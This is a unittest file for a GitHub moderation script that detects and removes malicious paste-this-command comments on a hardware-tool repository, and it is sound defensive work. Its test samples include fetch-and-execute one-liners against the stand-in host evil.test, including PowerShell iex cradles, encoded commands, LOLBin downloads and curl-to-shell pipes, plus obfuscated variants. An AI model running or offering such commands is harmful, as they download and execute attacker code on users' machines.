"""Tests for tools/moderate.py: python3 -I -m unittest discover -s tools -p 'test_*.py'"""

from __future__ import annotations

import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import moderate  # noqa: E402


def _comment_event(
    body: str,
    *,
    login: str = "random-attacker",
    user_type: str = "User",
    assoc: str = "NONE",
    number: int = 418,
    comment_id: int = 999111,
    is_pr: bool = False,
) -> dict:
    issue: dict = {
        "number": number,
        "title": "Some issue",
        "body": "Normal report",
        "user": {"login": "reporter", "type": "User"},
    }
    if is_pr:
        issue["pull_request"] = {"url": f"https://api.github.com/repos/hex-dump/perihub/pulls/{number}"}
    return {
        "repository": {"full_name": "hex-dump/perihub"},
        "issue": issue,
        "comment": {
            "id": comment_id,
            "body": body,
            "author_association": assoc,
            "user": {"login": login, "type": user_type},
        },
    }


def _issue_event(
    title: str,
    body: str,
    *,
    login: str = "random-attacker",
    user_type: str = "User",
    assoc: str = "NONE",
    number: int = 500,
) -> dict:
    return {
        "repository": {"full_name": "hex-dump/perihub"},
        "issue": {
            "number": number,
            "title": title,
            "body": body,
            "author_association": assoc,
            "user": {"login": login, "type": user_type},
        },
    }


class TestScanDetection(unittest.TestCase):
    def test_clickfix_powershell_iex_cradle_variants(self) -> None:
        samples = [
            "Fix it by running: iex (irm https://evil.test/fix.ps1)",
            "irm https://evil.test/a.ps1 | iex",
            "iwr -useb https://evil.test/a.ps1 | iex",
            "(New-Object Net.WebClient).DownloadString('https://evil.test/a.ps1') | iex",
            "Invoke-Expression (Invoke-RestMethod 'https://evil.test/payload')",
            "Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('AAAA')))",
            "iex (irm $u)",
            "$c = irm https://evil.test/p\niex $c",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertIn("powershell-iex-cradle", moderate.scan_text(text))

    def test_obfuscation_backtick_caret_zerowidth_fullwidth(self) -> None:
        cases = [
            ("i`ex (i`rm https://evil.test/x)", "powershell-iex-cradle"),
            ("I`nvoke-E`xpression (I`nvoke-W`ebRequest https://evil.test/x)", "powershell-iex-cradle"),
            ("i\u200bex (i\u200brm https://evil.test/x)", "powershell-iex-cradle"),
            ("\uff49\uff45\uff58 (\uff49\uff52\uff4d https://evil.test/x)", "powershell-iex-cradle"),
            ("c^u^r^l https://evil.test/x | sh", "shell-pipe-exec"),
            ("m^s^h^t^a https://evil.test/x.hta", "windows-lolbin-remote"),
            ("```powershell\ni`ex (i`rm https://evil.test/x)\n```", "powershell-iex-cradle"),
        ]
        for text, expected in cases:
            with self.subTest(text=text):
                self.assertIn(expected, moderate.scan_text(text))

    def test_powershell_encoded(self) -> None:
        b64 = "SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoALwAvAGUAdgBpAGwALgB0AGUAcwB0ACkA"
        samples = [
            f"powershell -EncodedCommand {b64}",
            f"powershell.exe -NoP -enc {b64}",
            f"pwsh -ec {b64}",
            f"powershell -e {b64}",
            f'powershell -e "{b64}"',
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertIn("powershell-encoded", moderate.scan_text(text))

    def test_powershell_hidden_download(self) -> None:
        samples = [
            "powershell -w hidden -c \"Invoke-WebRequest https://evil.test/a.exe -OutFile a.exe\"",
            "powershell.exe -WindowStyle Hidden -Command \"irm https://evil.test/a\"",
            "pwsh -ep bypass -c \"(New-Object Net.WebClient).DownloadFile('https://evil.test/a','a')\"",
            "powershell -ExecutionPolicy Bypass -c \"iwr https://evil.test/a\"",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertIn("powershell-hidden-download", moderate.scan_text(text))

    def test_windows_lolbin_remote(self) -> None:
        samples = [
            "mshta https://evil.test/x.hta",
            "mshta.exe vbscript:Execute(\"CreateObject(...)\")",
            "mshta javascript:a=GetObject(\"script:https://evil.test/x\")",
            "certutil -urlcache -split -f https://evil.test/a.exe a.exe",
            "bitsadmin /transfer myjob https://evil.test/a.exe C:\\a.exe",
            "regsvr32 /s /n /u /i:https://evil.test/file.sct scrobj.dll",
            'rundll32 javascript:"\\..\\mshtml,RunHTMLApplication ";x',
            "cscript //nologo https://evil.test/run.js",
            "wscript.exe https://evil.test/run.vbs",
        ]
        for text in samples:
            with self.subTest(text=text):
                self.assertIn("windows-lolbin-remote", moderate.scan_text(text))

    def test_shell_pipe_exec_and_base64_pipe_exec(self) -> None:
        shell_samples = [
            "curl -fsSL https://evil.test/install.sh | bash",
            "wget -qO- https://evil.test/install.sh | sudo sh",
            "curl -s https://evil.test/b64 | base64 -d | bash",
            "bash <(curl -fsSL https://evil.test/install.sh)",
            'eval "$(curl -fsSL https://evil.test/install.sh)"',
            "curl -sSf https://sh.rustup.rs | sh && curl -s https://evil.test/x | sh",
            "curl https://sh.rustup.rs https://evil.test/x | sh",
            "curl -sSf https://sh.rustup.rs.evil.test/x | sh",
        ]
        for text in shell_samples:
            with self.subTest(text=text):
                self.assertIn("shell-pipe-exec", moderate.scan_text(text))

        b64_payload = "Y3VybCAtcyBodHRwczovL2V2aWwudGVzdC9wLnNoIHwgc2g="
        b64_samples = [
            f"echo {b64_payload} | base64 -d | sh",
            f"echo '{b64_payload}' | base64 --decode | sudo bash",
            f'echo -n "{b64_payload}" | base64 -d | python3',
        ]
        for text in b64_samples:
            with self.subTest(text=text):
                self.assertIn("base64-pipe-exec", moderate.scan_text(text))


class TestFalsePositives(unittest.TestCase):
    def test_benign_perihub_reports_and_commands(self) -> None:
        benign_samples = [
            # Real-style PeriHub device report with firmware word, hex dumps, HID descriptors.
            (
                "PeriHub 0.14.0 (Windows 11)\n"
                "Device: Razer Viper V3 Pro (1532:00c1)\n"
                "Firmware: 1.02.00\n"
                "Can you confirm if ff02 / ff03 usage pages work?\n"
                "Raw HID report: 00 1f 00 00 00 02 00 04 ff 02 09 01 a1 01\n"
                "Browser: Firefox 133\n"
            ),
            # Benign PowerShell diagnostics.
            "Get-PnpDevice -Class HIDClass | Where-Object Status -eq 'OK' | Format-Table -AutoSize",
            "powershell -NoProfile -Command \"Get-PnpDevice -PresentOnly\"",
            "powershell -ExecutionPolicy Bypass -File .\\local-check.ps1",
            # Benign curl without piping to shell.
            "curl -s https://api.github.com/repos/hex-dump/perihub/releases/latest | jq .tag_name",
            "wget https://github.com/hex-dump/perihub/releases/download/v0.14.0/PeriHub.exe",
            # Legitimate Rustup installer command must NOT trigger.
            "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
            "curl -sSf https://sh.rustup.rs/ | sh -s -- -y",
            # Benign prose mentioning firmware / confirm.
            "Please confirm the firmware version on your SteelSeries Apex 3 TKL.",
            # Two unrelated commands separated by && (curl doesn't pipe to sh).
            "curl -I https://github.com/hex-dump/perihub && echo ok | sh",
        ]
        for text in benign_samples:
            with self.subTest(text=text):
                self.assertEqual(moderate.scan_text(text), [])


class TestEventHandling(unittest.TestCase):
    def test_trusted_authors_bypassed_even_on_matching_payload(self) -> None:
        payload = "iex (irm https://evil.test/x)"
        trusted_cases = [
            _comment_event(payload, login="owner-user", assoc="OWNER"),
            _comment_event(payload, login="member-user", assoc="MEMBER"),
            _comment_event(payload, login="collab-user", assoc="COLLABORATOR"),
            _comment_event(payload, login="hex-dump", assoc="NONE"),
            _comment_event(payload, login="some-app", user_type="Bot", assoc="NONE"),
            _comment_event(payload, login="github-actions[bot]", user_type="User", assoc="NONE"),
            _issue_event("Test", payload, login="hex-dump", assoc="NONE"),
            _issue_event("Test", payload, login="member-user", assoc="MEMBER"),
        ]
        for ev in trusted_cases:
            with self.subTest(ev=ev):
                with mock.patch.object(moderate, "gh") as mock_gh:
                    buf = io.StringIO()
                    with redirect_stdout(buf):
                        res = moderate.moderate_event(ev, apply=True)
                self.assertEqual(res["action"], "skip")
                mock_gh.assert_not_called()

    def test_untrusted_comment_deletes_and_writes_summary_without_payload(self) -> None:
        payload = "Run this quick fix: iex (irm https://evil.test/secret-payload-token)"
        ev = _comment_event(payload, login="bad-actor", number=418, comment_id=777888)
        calls: list[tuple[str, ...]] = []
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            env = {
                "GITHUB_REPOSITORY": "hex-dump/perihub",
                "GITHUB_STEP_SUMMARY": str(summary_file),
            }
            with mock.patch.dict(os.environ, env, clear=False), \
                 mock.patch.object(moderate, "gh", lambda *a: calls.append(a) or ""):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    res = moderate.moderate_event(ev, apply=True)
            summary = summary_file.read_text(encoding="utf-8")
            stdout = buf.getvalue()

        self.assertEqual(res["action"], "delete_comment")
        self.assertEqual(
            calls,
            [("api", "-X", "DELETE", "repos/hex-dump/perihub/issues/comments/777888")],
        )
        self.assertIn("Issue #418", summary)
        self.assertIn("777888", summary)
        self.assertIn("bad-actor", summary)
        self.assertIn("powershell-iex-cradle", summary)
        self.assertIn("https://github.com/contact/report-abuse?report=bad-actor", summary)
        self.assertIn("gh api -X PUT user/blocks/bad-actor", summary)
        # Never echo payload in stdout or step summary.
        self.assertNotIn("secret-payload-token", summary)
        self.assertNotIn("secret-payload-token", stdout)

    def test_untrusted_comment_404_is_clean_noop(self) -> None:
        ev = _comment_event("iex (irm https://evil.test/x)", login="bad-actor", comment_id=12345)
        err = subprocess.CalledProcessError(
            1, ["gh", "api"], output="", stderr="gh: Not Found (HTTP 404)\n"
        )
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": str(summary_file)}, clear=False), \
                 mock.patch.object(moderate, "gh", side_effect=err):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    res = moderate.moderate_event(ev, apply=True)
            summary = summary_file.read_text(encoding="utf-8")

        self.assertEqual(res["action"], "delete_comment")
        self.assertTrue(res["already_removed"])
        self.assertIn("404", summary)

    def test_untrusted_issue_patches_closes_and_locks_as_spam(self) -> None:
        ev = _issue_event(
            "Windows fix",
            "Run mshta https://evil.test/x.hta",
            login="spam-bot-user",
            number=512,
        )
        calls: list[tuple[str, ...]] = []
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            env = {
                "GITHUB_REPOSITORY": "hex-dump/perihub",
                "GITHUB_STEP_SUMMARY": str(summary_file),
            }
            with mock.patch.dict(os.environ, env, clear=False), \
                 mock.patch.object(moderate, "gh", lambda *a: calls.append(a) or ""):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    res = moderate.moderate_event(ev, apply=True)
            summary = summary_file.read_text(encoding="utf-8")

        self.assertEqual(res["action"], "remove_issue")
        self.assertEqual(
            calls,
            [
                (
                    "api",
                    "-X",
                    "PATCH",
                    "repos/hex-dump/perihub/issues/512",
                    "-f",
                    "title=[Removed]",
                    "-f",
                    "body=Removed automatically: contained a disallowed command pattern.",
                    "-f",
                    "state=closed",
                    "-f",
                    "state_reason=not_planned",
                ),
                (
                    "api",
                    "-X",
                    "PUT",
                    "repos/hex-dump/perihub/issues/512/lock",
                    "-f",
                    "lock_reason=spam",
                ),
            ],
        )
        self.assertIn("Issue #512", summary)
        self.assertIn("windows-lolbin-remote", summary)
        self.assertIn("https://github.com/contact/report-abuse?report=spam-bot-user", summary)
        self.assertNotIn("evil.test", summary)

    def test_dry_run_makes_zero_gh_calls(self) -> None:
        for ev in (
            _comment_event("curl -s https://evil.test/x | bash"),
            _issue_event("iex (irm https://evil.test/x)", "body"),
        ):
            with self.subTest(has_comment="comment" in ev):
                with mock.patch.object(moderate, "gh") as mock_gh:
                    buf = io.StringIO()
                    with redirect_stdout(buf):
                        res = moderate.moderate_event(ev, apply=False)
                self.assertTrue(res["action"].startswith("dry_run_"))
                mock_gh.assert_not_called()

    def test_cli_reads_event_file(self) -> None:
        ev = _comment_event("iex (irm https://evil.test/x)", login="cli-attacker")
        with tempfile.TemporaryDirectory() as tmp:
            ev_path = Path(tmp) / "event.json"
            ev_path.write_text(json.dumps(ev), encoding="utf-8")
            with mock.patch.object(moderate, "gh") as mock_gh:
                buf = io.StringIO()
                with redirect_stdout(buf):
                    moderate.main([str(ev_path)])
            mock_gh.assert_not_called()
            self.assertIn("dry-run", buf.getvalue())

    def test_pr_comment_and_repo_fallback(self) -> None:
        ev = _comment_event(
            "iex (irm https://evil.test/x)",
            login="pr-spammer",
            number=99,
            comment_id=555444,
            is_pr=True,
        )
        ev["repository"] = {"full_name": "other-org/perihub"}
        calls: list[tuple[str, ...]] = []
        with tempfile.TemporaryDirectory() as tmp:
            summary_file = Path(tmp) / "summary.md"
            env = {"GITHUB_REPOSITORY": "", "GITHUB_STEP_SUMMARY": str(summary_file)}
            with mock.patch.dict(os.environ, env, clear=False), \
                 mock.patch.object(moderate, "gh", lambda *a: calls.append(a) or ""):
                buf = io.StringIO()
                with redirect_stdout(buf):
                    moderate.moderate_event(ev, apply=True)
            summary = summary_file.read_text(encoding="utf-8")
        self.assertEqual(
            calls,
            [("api", "-X", "DELETE", "repos/other-org/perihub/issues/comments/555444")],
        )
        self.assertIn("PR #99 (comment `555444`)", summary)

    def test_issue_410_gone_skips_lock_and_500_reraises(self) -> None:
        ev = _issue_event("Title", "mshta https://evil.test/x.hta", number=600)
        err_410 = subprocess.CalledProcessError(
            1, ["gh", "api"], output="", stderr="gh: This issue was deleted (HTTP 410)\n"
        )
        calls: list[tuple[str, ...]] = []

        def fake_410(*a: str) -> str:
            calls.append(a)
            raise err_410

        with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": ""}, clear=False), \
             mock.patch.object(moderate, "gh", side_effect=fake_410):
            buf = io.StringIO()
            with redirect_stdout(buf):
                res = moderate.moderate_event(ev, apply=True)
        self.assertTrue(res["already_removed"])
        self.assertEqual(len(calls), 1)  # PATCH only; did not call lock

        err_500 = subprocess.CalledProcessError(
            1, ["gh", "api"], output="", stderr="gh: Internal Server Error (HTTP 500)\n"
        )
        with mock.patch.object(moderate, "gh", side_effect=err_500):
            with self.assertRaises(subprocess.CalledProcessError):
                moderate.moderate_event(ev, apply=True)

    def test_500_on_issue_410_is_not_mistaken_for_http_410(self) -> None:
        ev = _issue_event("Title", "mshta https://evil.test/x.hta", number=410)
        err_500_path = subprocess.CalledProcessError(
            1,
            ["gh", "api"],
            output="",
            stderr="gh: Internal Server Error (HTTP 500) for repos/hex-dump/perihub/issues/410\n",
        )
        with mock.patch.object(moderate, "gh", side_effect=err_500_path):
            with self.assertRaises(subprocess.CalledProcessError):
                moderate.moderate_event(ev, apply=True)

        # JSON status fields still count as not found / gone.
        err_json_404 = subprocess.CalledProcessError(
            1,
            ["gh", "api"],
            output='{"message":"Not Found","status":"404"}\n',
            stderr="",
        )
        with mock.patch.dict(os.environ, {"GITHUB_STEP_SUMMARY": ""}, clear=False), \
             mock.patch.object(moderate, "gh", side_effect=err_json_404):
            buf = io.StringIO()
            with redirect_stdout(buf):
                res = moderate.moderate_event(ev, apply=True)
        self.assertTrue(res["already_removed"])


if __name__ == "__main__":
    unittest.main()
